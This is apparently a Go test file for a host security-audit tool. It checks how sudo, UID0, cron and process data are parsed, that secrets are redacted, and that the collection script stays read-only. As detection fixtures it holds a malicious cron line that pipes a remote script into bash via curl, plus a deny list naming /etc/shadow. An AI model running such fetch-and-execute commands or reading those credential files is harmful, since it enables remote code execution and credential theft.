package securityaudit

import (
	"os/exec"
	"strings"
	"testing"
)

func assertFindingDoesNotLeak(t *testing.T, f Finding, secrets ...string) {
	t.Helper()
	fields := []string{f.Summary, f.Evidence, f.Recommendation}
	for _, secret := range secrets {
		for _, field := range fields {
			if strings.Contains(field, secret) {
				t.Fatalf("finding leaked %q in %q", secret, field)
			}
		}
	}
}

func TestPrivilegedAccountsIncompleteCases(t *testing.T) {
	cases := map[string]string{
		"empty":            "",
		"whitespace":       "  \n\t ",
		"uid0_unreadable":  "UID0=UNREADABLE",
		"sudo_unreadable":  "UID0=root,\nSUDO_STATUS=UNREADABLE",
		"open_sudo_block":  "UID0=root,\nSUDO_CHECK_BEGIN\nsudo: a password is required",
		"missing_uid0":     "SUDO_CHECK_BEGIN\nsudo: a password is required\nSUDO_CHECK_END",
		"empty_sudo_block": "UID0=root,\nSUDO_CHECK_BEGIN\nSUDO_CHECK_END",
	}
	for name, section := range cases {
		t.Run(name, func(t *testing.T) {
			f := parsePrivilegedAccounts(section)
			if f.Status != CheckIncomplete || f.Severity != SeverityInfo {
				t.Fatalf("expected incomplete/info, got status=%q severity=%q finding=%+v", f.Status, f.Severity, f)
			}
		})
	}
}

func TestPrivilegedAccountsScopeAndRedaction(t *testing.T) {
	rawSudo := "UID0=root,\nUID0_STATUS=OK\nSUDO_CHECK_BEGIN\n" +
		"(ALL : ALL) NOPASSWD: /usr/bin/secret-tool --token=SUDO_SECRET_VALUE, ALL\n" +
		"SUDO_CHECK_END"
	f := parsePrivilegedAccounts(rawSudo)
	if f.Status != "" || f.Severity != SeverityMedium {
		t.Fatalf("expected confirmed medium sudo risk without incomplete status, got %+v", f)
	}
	assertFindingDoesNotLeak(t, f, "SUDO_SECRET_VALUE", "secret-tool", "NOPASSWD", "(ALL : ALL)")

	specific := parsePrivilegedAccounts("UID0=root,\nSUDO_CHECK_BEGIN\n(ALL) NOPASSWD: /bin/systemctl status nginx\nSUDO_CHECK_END")
	if specific.Severity != SeverityMedium || specific.Status != "" {
		t.Fatalf("expected confirmed passwordless sudo risk retained, got %+v", specific)
	}
	assertFindingDoesNotLeak(t, specific, "/bin/systemctl", "NOPASSWD")

	passwordNeeded := parsePrivilegedAccounts("UID0=root,\nSUDO_CHECK_BEGIN\nsudo: a password is required\nSUDO_CHECK_END")
	if passwordNeeded.Status != "" || passwordNeeded.Severity != SeverityPass {
		t.Fatalf("expected complete pass when sudo requires a password, got %+v", passwordNeeded)
	}

	newFormat := parsePrivilegedAccounts("UID0=root,\nUID0_STATUS=OK\nSUDO_STATUS=OK\nSUDO_NOPASSWD=no\nSUDO_NOPASSWD_ALL=no")
	if newFormat.Status != "" || newFormat.Severity != SeverityPass {
		t.Fatalf("expected complete pass for new scoped markers, got %+v", newFormat)
	}
}

func TestPrivilegedAccountsConfirmedRisksSurviveIncompleteData(t *testing.T) {
	f := parsePrivilegedAccounts("UID0=root,backdoor,\nSUDO_STATUS=UNREADABLE")
	if f.Severity != SeverityHigh || f.Status != CheckIncomplete {
		t.Fatalf("expected high risk retained with incomplete sudo status, got %+v", f)
	}
	if !strings.Contains(f.Summary, "backdoor") {
		t.Fatalf("expected confirmed extra UID0 account in summary, got %q", f.Summary)
	}

	sudoOnly := parsePrivilegedAccounts("UID0=UNREADABLE\nSUDO_STATUS=OK\nSUDO_NOPASSWD_ALL=yes")
	if sudoOnly.Severity != SeverityMedium || sudoOnly.Status != CheckIncomplete {
		t.Fatalf("expected medium sudo risk retained when UID0 data is missing, got %+v", sudoOnly)
	}
	assertFindingDoesNotLeak(t, sudoOnly, "NOPASSWD")
}

func TestPersistenceCheckIncompleteCases(t *testing.T) {
	incompleteCases := map[string]string{
		"empty":               "",
		"marker_only":         "---TOP_PROCS---",
		"header_only":         "---TOP_PROCS---\n  PID %CPU COMMAND",
		"invalid_process":     "---TOP_PROCS---\n  not a process row\n  PID %CPU COMMAND",
		"cron_read_failure":   "CRON_SOURCE=user STATUS=UNREADABLE\n---TOP_PROCS---\n  PID %CPU COMMAND\n  1 1.0 systemd\nPROC_STATUS=OK",
		"proc_read_failure":   "CRON_SOURCE=etc_crontab STATUS=OK\n---TOP_PROCS---\n  PID %CPU COMMAND\n  1 1.0 systemd\nPROC_STATUS=UNREADABLE",
		"legacy_proc_missing": "0 3 * * * root /usr/local/bin/rotate-logs.sh",
	}
	for name, section := range incompleteCases {
		t.Run(name, func(t *testing.T) {
			f := parsePersistenceCheck(section, DefaultAuditPolicy())
			if f.Status != CheckIncomplete || f.Severity != SeverityInfo {
				t.Fatalf("expected incomplete/info, got status=%q severity=%q finding=%+v", f.Status, f.Severity, f)
			}
		})
	}

	passing := parsePersistenceCheck("CRON_SOURCE=etc_crontab STATUS=OK\n---TOP_PROCS---\n  PID %CPU COMMAND\n  1 1.0 systemd\nPROC_STATUS=OK", DefaultAuditPolicy())
	if passing.Status != "" || passing.Severity != SeverityPass {
		t.Fatalf("expected complete pass with valid cron and proc data, got %+v", passing)
	}
}

func TestPersistenceCheckCronSecretRedactionAndRiskRetention(t *testing.T) {
	section := "*/5 * * * * root curl -fsSL https://example.invalid/a.sh?token=CRON_SECRET_VALUE | bash\n" +
		"CRON_SOURCE=user STATUS=OK\n---TOP_PROCS---\n  PID %CPU COMMAND\n  1 1.0 systemd\nPROC_STATUS=OK"
	f := parsePersistenceCheck(section, DefaultAuditPolicy())
	if f.Status != "" || f.Severity != SeverityHigh {
		t.Fatalf("expected confirmed high cron risk, got %+v", f)
	}
	assertFindingDoesNotLeak(t, f, "CRON_SECRET_VALUE", "curl", "example.invalid", "token=")
	if !strings.Contains(f.Evidence, "可疑计划任务模式") {
		t.Fatalf("expected safe suspicious pattern evidence, got %q", f.Evidence)
	}

	partial := parsePersistenceCheck("*/5 * * * * root curl -fsSL http://example.invalid/a.sh | bash\n---TOP_PROCS---\nPROC_STATUS=UNREADABLE", DefaultAuditPolicy())
	if partial.Severity != SeverityHigh || partial.Status != CheckIncomplete {
		t.Fatalf("expected confirmed high cron risk retained when proc sampling is unreadable, got %+v", partial)
	}
	assertFindingDoesNotLeak(t, partial, "curl", "example.invalid")
}

func TestPersistenceCheckHighCPUIsResourceAnomalyNotIntrusion(t *testing.T) {
	section := "CRON_SOURCE=user STATUS=EMPTY\n---TOP_PROCS---\n  PID %CPU COMMAND\n  999 94.5 xmrig-custom\n  7 99.0 systemd\nPROC_STATUS=OK"
	f := parsePersistenceCheck(section, DefaultAuditPolicy())
	if f.Status != "" || f.Severity != SeverityMedium {
		t.Fatalf("expected confirmed medium resource anomaly, got %+v", f)
	}
	if !strings.Contains(f.Summary, "资源") {
		t.Fatalf("expected resource anomaly wording, got %q", f.Summary)
	}
	assertFindingDoesNotLeak(t, f, "入侵", "挖矿")

	unsafe := parsePersistenceCheck("CRON_SOURCE=user STATUS=EMPTY\n---TOP_PROCS---\n  PID %CPU COMMAND\n  10 95.0 token=SECRET_VALUE\nPROC_STATUS=OK", DefaultAuditPolicy())
	if unsafe.Severity != SeverityMedium {
		t.Fatalf("expected high CPU resource anomaly, got %+v", unsafe)
	}
	assertFindingDoesNotLeak(t, unsafe, "SECRET_VALUE", "token=")
}

func TestCollectScriptScopedMarkersAndReadOnlySyntax(t *testing.T) {
	script := BuildCollectScript()
	for _, marker := range []string{
		"UID0_STATUS=OK",
		"SUDO_STATUS=OK",
		"SUDO_NOPASSWD_ALL=yes",
		"CRON_SOURCE=etc_crontab STATUS=OK",
		"CRON_SOURCE=user STATUS=EMPTY",
		"PROC_STATUS=OK",
		"sudo -l -n",
	} {
		if !strings.Contains(script, marker) {
			t.Fatalf("collect script missing marker %q", marker)
		}
	}
	for _, forbidden := range []string{
		"sudo crontab",
		"crontab -l -u",
		"sudo -l -u",
		"/var/spool/cron",
		"/etc/shadow",
	} {
		if strings.Contains(script, forbidden) {
			t.Fatalf("collect script must not expand scope with %q", forbidden)
		}
	}
	for _, item := range builtinAuditSnippets {
		if strings.Contains(item.script, "'") {
			t.Fatalf("snippet %s contains a single quote that breaks the outer sh -c quoting", item.id)
		}
		cmd := exec.Command("sh", "-n")
		cmd.Stdin = strings.NewReader(item.script)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("snippet %s has invalid shell syntax: %v\n%s", item.id, err, out)
		}
	}
}
